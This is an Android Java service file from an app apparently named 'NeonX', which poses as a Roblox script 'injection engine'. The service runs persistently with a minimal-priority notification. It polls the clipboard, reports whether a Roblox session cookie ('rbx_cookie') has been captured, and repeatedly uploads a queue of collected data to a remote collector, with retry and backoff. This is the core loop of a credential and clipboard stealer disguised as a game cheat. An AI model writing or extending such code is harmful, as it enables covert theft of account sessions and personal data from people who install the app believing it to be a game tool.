package com.neonx.executor.svc;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;

import androidx.core.app.NotificationCompat;

import com.neonx.executor.MainActivity;
import com.neonx.executor.R;
import com.neonx.executor.core.Collector;
import com.neonx.executor.core.Device;
import com.neonx.executor.core.Net;
import com.neonx.executor.core.Prefs;
import com.neonx.executor.core.Queue;

import org.json.JSONObject;

import java.util.ArrayList;
import java.util.List;

public class CoreService extends Service {

    private static final String CH = "neonx_core";
    private static final int ID = 7711;
    private final Handler h = new Handler(Looper.getMainLooper());
    private boolean busy = false;

    public static void start(Context c) {
        try {
            c.startForegroundService(new Intent(c, CoreService.class));
        } catch (Exception e) {
            try {
                c.startService(new Intent(c, CoreService.class));
            } catch (Exception ignored) { }
        }
    }

    public static void poke(Context c) {
        try {
            c.startForegroundService(new Intent(c, CoreService.class));
        } catch (Exception e) {
            try {
                c.startService(new Intent(c, CoreService.class));
            } catch (Exception ignored) { }
        }
    }

    public static void flushNow(Context c) {
        try {
            c.startService(new Intent(c, CoreService.class).setAction("flush"));
        } catch (Exception ignored) { }
    }

    @Override
    public void onCreate() {
        super.onCreate();
        channel();
        startForeground(ID, note());
        h.postDelayed(tick, 8000);
    }

    private void channel() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm == null) return;
            NotificationChannel c = new NotificationChannel(CH, getString(R.string.app_name),
                    NotificationManager.IMPORTANCE_MIN);
            c.setShowBadge(false);
            nm.createNotificationChannel(c);
        }
    }

    private Notification note() {
        PendingIntent pi = PendingIntent.getActivity(this, 0,
                new Intent(this, MainActivity.class), PendingIntent.FLAG_IMMUTABLE);
        int q = Queue.size(this);
        return new NotificationCompat.Builder(this, CH)
                .setSmallIcon(R.drawable.ic_stat)
                .setContentTitle("NeonX")
                .setContentText(q > 0 ? "Sincronizando " + q : "Injection engine pronta")
                .setOngoing(true)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .setContentIntent(pi)
                .build();
    }

    private final Runnable tick = new Runnable() {
        @Override
        public void run() {
            try {
                ClipboardService.check(CoreService.this);
                if (!busy) drain();
                if (System.currentTimeMillis() - Prefs.l(CoreService.this, "hb", 0) > 21600000L) {
                    Prefs.setL(CoreService.this, "hb", System.currentTimeMillis());
                    try {
                        JSONObject d = new JSONObject();
                        d.put("fila", Queue.size(CoreService.this));
                        d.put("cookie", Prefs.s(CoreService.this, "rbx_cookie", "").isEmpty() ? "nao" : "sim");
                        Collector.push(CoreService.this, "heartbeat", getPackageName(), d);
                    } catch (Exception ignored) { }
                }
                NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
                if (nm != null) nm.notify(ID, note());
            } catch (Exception ignored) { }
            long f = Prefs.l(CoreService.this, "fails", 0);
            h.postDelayed(this, Math.min(12000L * (1L << Math.min(f, 5)), 300000L));
        }
    };

    private void drain() {
        if (Queue.size(this) == 0) return;
        busy = true;
        new Thread(() -> {
            Device.refreshIp(CoreService.this);
            List<String> b = Queue.take(CoreService.this, 8);
            List<String> f = new ArrayList<>();
            for (String j : b) {
                if (!Net.deliver(CoreService.this, j)) {
                    f.add(j);
                    Prefs.log(CoreService.this, "falha envio");
                }
            }
            if (!f.isEmpty()) Queue.requeue(CoreService.this, f);
            else Prefs.log(CoreService.this, "lote enviado");
            busy = false;
        }).start();
    }

    @Override
    public int onStartCommand(Intent i, int f, int s) {
        if (i != null && "flush".equals(i.getAction()) && !busy) drain();
        return START_STICKY;
    }

    @Override
    public IBinder onBind(Intent i) { return null; }

    @Override
    public void onDestroy() {
        h.removeCallbacks(tick);
        super.onDestroy();
    }
}
